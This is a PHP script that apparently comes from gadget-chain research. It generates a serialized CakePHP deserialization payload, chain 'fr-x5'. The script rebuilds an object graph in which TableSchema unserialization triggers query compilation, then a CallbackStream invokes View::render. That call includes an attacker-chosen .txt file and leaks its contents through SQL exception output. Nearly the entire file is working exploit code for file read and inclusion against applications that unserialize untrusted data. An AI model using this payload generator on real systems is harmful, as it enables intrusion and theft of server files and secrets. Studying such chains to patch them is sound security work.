<?php
/**
 * PHP deserialization-chain payload generator
 * project: cakephp  chain: fr-x5
 * chain: TableSchema::__unserialize → same query-compile traversal -> CallbackStream -> [View,'render'] → include (.txt) -> content into compiled SQL -> exception output
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fr-x5.php > payload.ser
 */

namespace Cake\Database\Schema {
#[\AllowDynamicProperties]
class TableSchema {
    public $_table;
    public $_columns;
    public $_typeMap;
    public $_indexes;
    public $_constraints;
    public $_options;
    public $_temporary;
}
}

namespace Cake\Database\Query {
#[\AllowDynamicProperties]
class SelectQuery {
    public $_connection;
    public $connectionRole;
    public $_type;
    public $_parts;
    public $_dirty;
    public $_statement;
    public $_valueBinder;
    public $_functionsBuilder;
    public $visitedExpressions;
    public $_typeMap;
    public $_resultDecorators;
    public $_results;
    public $bufferedResults;
    public $_selectTypeMap;
    public $typeCastEnabled;
}
}

namespace Cake\Database {
#[\AllowDynamicProperties]
class Connection {
    public $readDriver;
    public $writeDriver;
    public $_transactionLevel;
    public $_transactionStarted;
    public $_useSavePoints;
    public $cacher;
    public $_schemaCollection;
    public $nestedTransactionRollbackException;
    public $afterCommitCallbacks;
    public $_eventClass;
}
}

namespace Cake\Database\Driver {
#[\AllowDynamicProperties]
class Sqlite {
    public $pdo;
    public $_config;
    public $_baseConfig;
    public $_autoQuoting;
    public $_startQuote;
    public $_endQuote;
    public $quoter;
    public $_version;
    public $logQueries;
    public $connectRetries;
    public $logger;
    public $_supportsWindowFunctions;
    public $_dateParts;
    public $featureVersions;
}
}

namespace Cake\Database\Expression {
#[\AllowDynamicProperties]
class QueryExpression {
    public $_conjunction;
    public $_conditions;
    public $_typeMap;
}
}

namespace Cake\Http {
#[\AllowDynamicProperties]
class CallbackStream {
    public $callback;
}
}

namespace Cake\View {
#[\AllowDynamicProperties]
class View {
    public $_helpers;
    public $Blocks;
    public $plugin;
    public $name;
    public $helpers;
    public $templatePath;
    public $template;
    public $layout;
    public $layoutPath;
    public $autoLayout;
    public $viewVars;
    public $_ext;
    public $subDir;
    public $theme;
    public $elementCache;
    public $configMergeStrategy;
    public $_passedVars;
    public $_defaultConfig;
    public $_paths;
    public $_pathsForPlugin;
    public $_parents;
    public $_current;
    public $_currentType;
    public $_stack;
    public $_viewBlockClass;
    public $_eventClass;
    public $_config;
    public $_configInitialized;
}

#[\AllowDynamicProperties]
class ViewBlock {
    public $_blocks;
    public $_active;
    public $_discardActiveBufferOnEnd;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Cake\\Database\\Schema\\TableSchema'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00_table", "\x00*\x00_columns", "\x00*\x00_typeMap", "\x00*\x00_indexes", "\x00*\x00_constraints", "\x00*\x00_options", "\x00*\x00_temporary"];
setp($v1, "_table", "hunt");
setp($v1, "_columns", []);
setp($v1, "_typeMap", []);
$v7 = (new \ReflectionClass('Cake\\Database\\Query\\SelectQuery'))->newInstanceWithoutConstructor();
$v7->__props = ["\x00*\x00_connection", "\x00*\x00connectionRole", "\x00*\x00_type", "\x00*\x00_parts", "\x00*\x00_dirty", "\x00*\x00_statement", "\x00*\x00_valueBinder", "\x00*\x00_functionsBuilder", "\x00*\x00visitedExpressions", "\x00*\x00_typeMap", "\x00*\x00_resultDecorators", "\x00*\x00_results", "\x00*\x00bufferedResults", "\x00*\x00_selectTypeMap", "\x00*\x00typeCastEnabled"];
$v8 = (new \ReflectionClass('Cake\\Database\\Connection'))->newInstanceWithoutConstructor();
$v8->__props = ["\x00*\x00readDriver", "\x00*\x00writeDriver", "\x00*\x00_transactionLevel", "\x00*\x00_transactionStarted", "\x00*\x00_useSavePoints", "\x00*\x00cacher", "\x00*\x00_schemaCollection", "\x00*\x00nestedTransactionRollbackException", "\x00*\x00afterCommitCallbacks", "\x00*\x00_eventClass"];
$v9 = (new \ReflectionClass('Cake\\Database\\Driver\\Sqlite'))->newInstanceWithoutConstructor();
$v9->__props = ["\x00*\x00pdo", "\x00*\x00_config", "\x00*\x00_baseConfig", "\x00*\x00_autoQuoting", "\x00*\x00_startQuote", "\x00*\x00_endQuote", "\x00*\x00quoter", "\x00*\x00_version", "\x00*\x00logQueries", "\x00*\x00connectRetries", "\x00*\x00logger", "\x00*\x00_supportsWindowFunctions", "\x00*\x00_dateParts", "\x00*\x00featureVersions"];
setp($v9, "pdo", null);
setp($v9, "_config", ["className" => "Sqlite"]);
setp($v9, "_baseConfig", ["persistent" => false, "username" => null, "password" => null, "database" => ":memory:", "encoding" => "utf8", "mask" => 420, "cache" => null, "mode" => null, "flags" => [], "init" => []]);
setp($v9, "_autoQuoting", false);
setp($v9, "_startQuote", "\"");
setp($v9, "_endQuote", "\"");
setp($v9, "quoter", null);
setp($v9, "_version", null);
setp($v9, "logQueries", false);
setp($v9, "connectRetries", 0);
setp($v9, "logger", null);
setp($v9, "_supportsWindowFunctions", null);
setp($v9, "_dateParts", ["day" => "d", "hour" => "H", "month" => "m", "minute" => "M", "second" => "S", "week" => "W", "year" => "Y"]);
setp($v9, "featureVersions", ["cte" => "3.8.3", "string-agg" => "3.44.0", "window" => "3.28.0"]);
setp($v8, "readDriver", $v9);
setp($v8, "writeDriver", $v9);
setp($v8, "_transactionLevel", 0);
setp($v8, "_transactionStarted", false);
setp($v8, "_useSavePoints", false);
setp($v8, "cacher", null);
setp($v8, "_schemaCollection", null);
setp($v8, "nestedTransactionRollbackException", null);
setp($v8, "afterCommitCallbacks", []);
setp($v8, "_eventClass", "Cake\\Event\\Event");
setp($v7, "_connection", $v8);
setp($v7, "connectionRole", "write");
setp($v7, "_type", "select");
$v65 = (new \ReflectionClass('Cake\\Database\\Expression\\QueryExpression'))->newInstanceWithoutConstructor();
$v65->__props = ["\x00*\x00_conjunction", "\x00*\x00_conditions", "\x00*\x00_typeMap"];
setp($v65, "_conjunction", "AND");
$v68 = (new \ReflectionClass('Cake\\Http\\CallbackStream'))->newInstanceWithoutConstructor();
$v68->__props = ["\x00*\x00callback"];
$v70 = (new \ReflectionClass('Cake\\View\\View'))->newInstanceWithoutConstructor();
$v70->__props = ["\x00*\x00_helpers", "\x00*\x00Blocks", "\x00*\x00plugin", "\x00*\x00name", "\x00*\x00helpers", "\x00*\x00templatePath", "\x00*\x00template", "\x00*\x00layout", "\x00*\x00layoutPath", "\x00*\x00autoLayout", "\x00*\x00viewVars", "\x00*\x00_ext", "\x00*\x00subDir", "\x00*\x00theme", "\x00*\x00elementCache", "\x00*\x00configMergeStrategy", "\x00*\x00_passedVars", "\x00*\x00_defaultConfig", "\x00*\x00_paths", "\x00*\x00_pathsForPlugin", "\x00*\x00_parents", "\x00*\x00_current", "\x00*\x00_currentType", "\x00*\x00_stack", "\x00*\x00_viewBlockClass", "\x00*\x00_eventClass", "\x00*\x00_config", "\x00*\x00_configInitialized"];
setp($v70, "_helpers", null);
$v72 = (new \ReflectionClass('Cake\\View\\ViewBlock'))->newInstanceWithoutConstructor();
$v72->__props = ["\x00*\x00_blocks", "\x00*\x00_active", "\x00*\x00_discardActiveBufferOnEnd"];
setp($v72, "_blocks", []);
setp($v72, "_active", []);
setp($v72, "_discardActiveBufferOnEnd", false);
setp($v70, "Blocks", $v72);
setp($v70, "plugin", null);
setp($v70, "name", "");
setp($v70, "helpers", []);
setp($v70, "templatePath", "/");
setp($v70, "template", "data/phpggc-hunt/projects/cakephp/exh/proof/fr-x5-secret");
setp($v70, "layout", "default");
setp($v70, "layoutPath", "");
setp($v70, "autoLayout", false);
setp($v70, "viewVars", []);
setp($v70, "_ext", ".txt");
setp($v70, "subDir", "");
setp($v70, "theme", null);
setp($v70, "elementCache", "default");
setp($v70, "configMergeStrategy", "deep");
setp($v70, "_passedVars", [0 => "viewVars", 1 => "autoLayout", 2 => "helpers", 3 => "template", 4 => "layout", 5 => "name", 6 => "theme", 7 => "layoutPath", 8 => "templatePath", 9 => "plugin", 10 => "configMergeStrategy"]);
setp($v70, "_defaultConfig", []);
setp($v70, "_paths", [0 => ""]);
setp($v70, "_pathsForPlugin", []);
setp($v70, "_parents", []);
setp($v70, "_current", "");
setp($v70, "_currentType", "");
setp($v70, "_stack", []);
setp($v70, "_viewBlockClass", "Cake\\View\\ViewBlock");
setp($v70, "_eventClass", "Cake\\Event\\Event");
setp($v70, "_config", []);
setp($v70, "_configInitialized", false);
setp($v68, "callback", [0 => $v70, 1 => "render"]);
setp($v65, "_conditions", [0 => $v68]);
setp($v65, "_typeMap", null);
setp($v7, "_parts", ["comment" => null, "with" => [], "select" => [], "optimizerHint" => [], "modifier" => [], "distinct" => false, "from" => [], "join" => [], "where" => $v65, "group" => [], "having" => null, "window" => [], "order" => null, "limit" => null, "offset" => null, "union" => [], "except" => [], "epilog" => null, "intersect" => []]);
setp($v7, "_dirty", false);
setp($v7, "_statement", null);
setp($v7, "_valueBinder", null);
setp($v7, "_functionsBuilder", null);
setp($v7, "visitedExpressions", null);
setp($v7, "_typeMap", null);
setp($v7, "_resultDecorators", []);
setp($v7, "_results", null);
setp($v7, "bufferedResults", true);
setp($v7, "_selectTypeMap", null);
setp($v7, "typeCastEnabled", true);
setp($v1, "_indexes", ["hunt_idx" => ["type" => $v7]]);
setp($v1, "_constraints", []);
setp($v1, "_options", []);
setp($v1, "_temporary", false);

echo hunt_ws($v1);
}
